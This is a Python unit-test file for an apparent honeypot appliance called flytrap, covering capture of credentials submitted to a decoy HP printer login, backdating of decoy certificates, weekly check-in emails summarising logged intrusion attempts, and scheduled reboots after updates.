    def test_hp_windows_sign_in_keeps_the_user_name(self):
        body = b"agentIdSelect=hp_WindowsAuth&UserNameTextBox=jbloggs&PasswordTextBox=pw1&CSRFToken=x"
        req = self.http.Request("POST", "/hp/device/SignIn/Index", "", "HTTP/1.1",
                                {"content-type": "application/x-www-form-urlencoded"}, body)
        self.assertEqual(self.http._extract_creds(req)[0][:2], ("jbloggs", "pw1"))


class CertTests(unittest.TestCase):
    def test_subject_parsing_and_backdate(self):
        from flytrap import certs
        self.assertEqual(certs.parse_subject("/C=US/O=Acme Corp/CN=fw01.acme.local"),
                         [("C", "US"), ("O", "Acme Corp"), ("CN", "fw01.acme.local")])
        days = {certs.backdate_days(f"host{i}/nic1") for i in range(50)}
        self.assertTrue(all(200 <= d < 1100 for d in days))
        self.assertGreater(len(days), 10)
        self.assertEqual(certs.backdate_days("a/nic1"), certs.backdate_days("a/nic1"))



class HeartbeatTests(unittest.TestCase):
    """Weekly check-in email (1.2.3)."""

    def setUp(self):
        from flytrap import heartbeat
        self.hb = heartbeat
        self.tmp = tempfile.mkdtemp()
        self.cfg = load_cfg(self.tmp)

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_parse(self):
        self.assertEqual(self.hb.parse("Mon 09:00"), (0, 9, 0))
        self.assertEqual(self.hb.parse("friday 17:30"), (4, 17, 30))
        for off in ("off", "", None, "OFF"):
            self.assertIsNone(self.hb.parse(off))
        for bad in ("Mon", "9:00", "Xyz 09:00", "Mon 24:00", "Mon 09:60"):
            with self.assertRaises(ValueError):
                self.hb.parse(bad)

    def test_last_slot(self):
        # 2026-12-02 is a Wednesday
        wed_noon = 1796212800.0
        self.assertEqual(time.strftime("%a %H:%M", time.gmtime(wed_noon)), "Wed 12:00")
        s = self.hb.last_slot(wed_noon, (0, 9, 0))
        self.assertEqual(time.strftime("%Y-%m-%d %a %H:%M", time.gmtime(s)), "2026-11-30 Mon 09:00")
        s = self.hb.last_slot(wed_noon, (2, 13, 0))    # later today: last week's
        self.assertEqual(time.strftime("%Y-%m-%d %a %H:%M", time.gmtime(s)), "2026-11-25 Wed 13:00")
        s = self.hb.last_slot(wed_noon, (2, 12, 0))    # exactly now
        self.assertEqual(s, wed_noon)

    def _write_logs(self, now):
        import gzip
        old, recent = now - 9 * 86400, now - 2 * 86400
        lines = [
            {"kind": "login", "ts": recent, "src_ip": "192.0.2.99", "detail": {}},
            {"kind": "exploit", "ts": recent, "src_ip": "192.0.2.99", "detail": {}},
            {"kind": "syn", "ts": recent, "src_ip": "192.0.2.60", "detail": {"whitelisted": True}},
            {"kind": "incident_summary", "src_ip": "192.0.2.99", "last": recent, "personas": ["apc-ups"],
             "logins": 1},
            {"kind": "login", "ts": old, "src_ip": "192.0.2.98", "detail": {}},
        ]
        with open(os.path.join(self.tmp, "events.jsonl"), "w") as fh:
            fh.write(json.dumps(lines[0]) + "\nnot json\n" + json.dumps(lines[1]) + "\n")
        with open(os.path.join(self.tmp, "events.jsonl.1"), "w") as fh:
            fh.write(json.dumps(lines[2]) + "\n" + json.dumps(lines[3]) + "\n")
        with gzip.open(os.path.join(self.tmp, "events.jsonl.2.gz"), "wt") as fh:
            fh.write(json.dumps(lines[4]) + "\n")

    def test_week_stats_reads_rotated_logs(self):
        now = time.time()
        self._write_logs(now)
        st = self.hb.week_stats(self.tmp, now)
        self.assertEqual((st["alerts"], st["logins"], st["exploits"], st["whitelisted"], st["sources"]),
                         (1, 1, 1, 1, 1))     # the 9-day-old login is outside the week

    def test_render_subjects(self):
        now = time.time()
        quiet = {"alerts": 0, "logins": 0, "exploits": 0, "events": 0, "whitelisted": 3, "sources": 0,
                 "incidents": []}
        subj, text, body = self.hb.render(self.cfg, quiet, True, now)
        self.assertIn("UPS-03 check-in: quiet week", subj)
        self.assertIn("Nobody has touched me", body)
        self.assertIn("Mon 09:00 UTC", body)
        self.assertNotIn("\u2014", body + text)
        busy = dict(quiet, alerts=2, events=5, sources=2,
                    incidents=[{"src_ip": "192.0.2.99", "last": now, "personas": ["apc-ups"], "logins": 1}])
        subj, _, body = self.hb.render(self.cfg, busy, True, now)
        self.assertIn("2 alerts this week", subj)
        self.assertIn("192.0.2.99", body)
        subj, _, body = self.hb.render(self.cfg, quiet, False, now)
        self.assertIn("DECOYS NOT RUNNING", subj)

    def test_run_is_due_once_a_week(self):
        sent = []

        class M:
            def __init__(self, cfg):
                self.spool = os.path.join(cfg.state_dir, "outbox")
                self.last_error = ""

            async def send(self, subject, text, html_body, spool=True):
                sent.append(subject)
                return True

        from flytrap import mailers
        orig, mailers.Mailer = mailers.Mailer, M
        orig_run, self.hb.daemon_running = self.hb.daemon_running, lambda: True
        try:
            mon_0930 = 1796031000.0       # 2026-11-30 Mon 09:30 UTC
            self.assertEqual(time.strftime("%a %H:%M", time.gmtime(mon_0930)), "Mon 09:30")
            run = lambda t, force=False: asyncio.run(self.hb.run(self.cfg, now=t, force=force))
            self.assertEqual(run(mon_0930 - 3 * 86400), 0)     # first run: starts the clock, no email
            self.assertEqual(sent, [])
            self.assertEqual(run(mon_0930), 0)                  # slot passed since: due
            self.assertEqual(len(sent), 1)
            run(mon_0930 + 3600)                                # same week: not again
            run(mon_0930 + 6 * 86400)
            self.assertEqual(len(sent), 1)
            run(mon_0930 + 7 * 86400 + 600)                     # next Monday
            self.assertEqual(len(sent), 2)
            run(mon_0930 + 7 * 86400 + 900, force=True)         # flytrap-test-email --heartbeat
            self.assertEqual(len(sent), 3)
            run(mon_0930 + 7 * 86400 + 1200)                    # a forced send does not move the clock
            self.assertEqual(len(sent), 3)
            self.cfg.alerts.heartbeat = "off"
            run(mon_0930 + 14 * 86400)
            self.assertEqual(len(sent), 3)
            self.cfg.alerts.heartbeat = "Mon 9"
            self.assertEqual(run(mon_0930 + 14 * 86400), 2)     # bad setting: reported, not sent
        finally:
            mailers.Mailer, self.hb.daemon_running = orig, orig_run

    def test_units_and_upgrade(self):
        from flytrap import upgrade
        for unit in ("flytrap-heartbeat.timer", "flytrap-heartbeat.service"):
            rel = "etc/systemd/system/" + unit
            self.assertTrue(os.path.exists(os.path.join(HERE, "..", "rootfs", rel)))
            self.assertTrue(upgrade.path_ok(rel))
        self.assertIn("flytrap-heartbeat.timer", upgrade.ENABLE)
        with open(os.path.join(HERE, "..", "provision", "provision.sh")) as fh:
            self.assertIn("flytrap-heartbeat.timer", fh.read())
        with open(os.path.join(HERE, "..", "rootfs", "etc/systemd/system/flytrap-heartbeat.service")) as fh:
            svc = fh.read()
        self.assertIn("User=flytrap", svc)
        self.assertIn("LoadCredential=mail_key:/etc/flytrap/mail.key", svc)

    def test_bad_setting_is_flagged_by_apply(self):
        cfg = tomllib.loads(CFG)
        cfg["alerts"]["heartbeat"] = "someday"
        problems = appliance.validate(cfg, {"nic1": "ens160", "nic1.40": "ens160.40", "nic2": "ens192"}, True)
        self.assertTrue(any("heartbeat" in p for p in problems), problems)

    def test_apply_starts_the_timer_after_an_upgrade(self):
        import inspect
        from flytrap import upgrade
        self.assertIn('"flytrap-heartbeat.timer"', inspect.getsource(appliance.apply))
        self.assertIn('"--now"', inspect.getsource(upgrade.activate))


class RebootTests(unittest.TestCase):
    """Restart after updates, and the email when it is overdue (1.2.6)."""

    def setUp(self):
        from flytrap import mailers, reboot
        self.rb, self.mailers = reboot, mailers
        self.tmp = tempfile.mkdtemp()
        self.cfg = load_cfg(self.tmp)
        self.saved = (reboot.FLAG, reboot.PKGS, reboot._boot_id, reboot.dpkg_busy, reboot.subprocess.run, mailers.Mailer)
        reboot.FLAG, reboot.PKGS = os.path.join(self.tmp, "flag"), os.path.join(self.tmp, "flag.pkgs")
        self.boot, self.busy, self.cmds, self.sent, self.ok = "boot-1", False, [], [], True
        reboot._boot_id = lambda: self.boot
        reboot.dpkg_busy = lambda: self.busy
        case = self

        class R:
            returncode, stderr = 0, b""

        def fake_run(cmd, **kw):
            case.cmds.append(cmd)
            return R()

        class M:
            last_error = "no route"

            def __init__(self, cfg):
                pass

            async def send(self, subject, text, html_body, spool=True):
                if case.ok:
                    case.sent.append((subject, text, html_body))
                return case.ok

        reboot.subprocess.run, mailers.Mailer = fake_run, M

    def tearDown(self):
        rb = self.rb
        rb.FLAG, rb.PKGS, rb._boot_id, rb.dpkg_busy, rb.subprocess.run, self.mailers.Mailer = self.saved
        shutil.rmtree(self.tmp, ignore_errors=True)

    def flag(self, when):
        for path, text in ((self.rb.FLAG, ""), (self.rb.PKGS, "linux-image-6.1.0-58-amd64\n" * 2)):
            with open(path, "w") as fh:
                fh.write(text)
            os.utime(path, (when, when))

    def test_parse_time(self):
        self.assertEqual(self.rb.parse_time("03:30"), 210)
        self.assertEqual(self.rb.parse_time(""), 210)
        for bad in ("3", "24:00", "03:60", "half three"):
            with self.assertRaises(ValueError):
                self.rb.parse_time(bad)

    def test_restarts_only_when_wanted_in_the_window_and_idle(self):
        conf = os.path.join(self.tmp, "reboot.toml")
        with open(conf, "w") as fh:
            fh.write('[appliance]\nreboot_time = "23:30"\n')
        at = lambda h, m: time.mktime((2026, 12, 14, h, m, 0, 0, 0, -1))
        go = lambda h, m: self.rb.restart_if_due(conf, now=at(h, m))
        self.assertFalse(go(23, 35))                 # nothing pending
        self.flag(at(6, 13))
        self.assertFalse(go(23, 29))
        self.assertFalse(go(3, 30))                  # the default time is not used when one is set
        self.busy = True
        self.assertFalse(go(23, 30))                 # apt is working
        self.assertEqual(self.cmds, [])
        self.busy = False
        self.assertTrue(go(23, 35))
        self.assertTrue(go(0, 25))                   # the hour runs past midnight
        self.assertFalse(go(0, 30))
        self.assertEqual(self.cmds[0], ["systemctl", "reboot"])
        with open(conf, "w") as fh:
            fh.write('[appliance]\nreboot_time = "soon"\n')
        self.assertTrue(go(3, 30))                   # bad setting: the default

    def test_email_when_overdue_then_weekly(self):
        t0 = 1796000000.0
        run = lambda t: asyncio.run(self.rb.notify(self.cfg, now=t))
        self.assertEqual(run(t0), 0)                 # nothing pending
        self.flag(t0)
        run(t0 + 3600)
        run(t0 + 25 * 3600)
        self.assertEqual(self.sent, [])              # the nightly restart may still do it
        self.ok = False
        self.assertEqual(run(t0 + 26 * 3600), 1)     # failed send: retried next hour
        self.ok = True
        self.flag(t0 + 26 * 3600)                    # a later update touches the flag: the clock holds
        self.assertEqual(run(t0 + 27 * 3600), 0)
        self.assertEqual(len(self.sent), 1)
        subject, text, body = self.sent[0]
        self.assertIn("RESTART NEEDED on UPS-03", subject)
        self.assertEqual(text.count("linux-image-6.1.0-58-amd64"), 1)
        self.assertNotIn("\u2014", body + text)
        run(t0 + 6 * 86400)
        self.assertEqual(len(self.sent), 1)
        run(t0 + 9 * 86400)
        self.assertEqual(len(self.sent), 2)
        self.boot = "boot-2"                         # restarted, then a new update wants another one
        self.flag(t0 + 9 * 86400 + 3600)
        run(t0 + 9 * 86400 + 7200)
        self.assertEqual(len(self.sent), 2)

    def test_check_in_mentions_it(self):
        from flytrap import heartbeat
        st = {"alerts": 0, "logins": 0, "exploits": 0, "events": 0, "whitelisted": 0, "sources": 0, "incidents": []}
        self.assertNotIn("Restart needed", heartbeat.render(self.cfg, st, True, time.time())[1])
        self.flag(time.time())
        text = heartbeat.render(self.cfg, st, True, time.time(), 0, self.rb.pending())[1]
        self.assertIn("Restart needed for updates", text)

    def test_wiring(self):
        import inspect
        from flytrap import upgrade
        self.assertIn("flytrap-reboot.timer", upgrade.ENABLE)
        self.assertIn('"flytrap-reboot.timer"', inspect.getsource(appliance.apply))
        with open(os.path.join(HERE, "..", "provision", "provision.sh")) as fh:
            self.assertIn("flytrap-reboot.timer", fh.read())
        for unit in ("flytrap-reboot.timer", "flytrap-reboot.service"):
            self.assertTrue(os.path.exists(os.path.join(HERE, "..", "rootfs", "etc/systemd/system", unit)))
            self.assertTrue(upgrade.path_ok("etc/systemd/system/" + unit))
        apt = appliance.render_apt({"appliance": {"reboot_time": "04:00"}})["etc/apt/apt.conf.d/52flytrap-unattended"]
        self.assertIn('Automatic-Reboot "false"', apt)
        cfg = tomllib.loads(CFG)
        cfg["appliance"]["reboot_time"] = "soon"
        problems = appliance.validate(cfg, {"nic1": "ens160", "nic1.40": "ens160.40", "nic2": "ens192"}, True)
        self.assertTrue(any("reboot_time" in x for x in problems), problems)


if __name__ == "__main__":
    unittest.main()
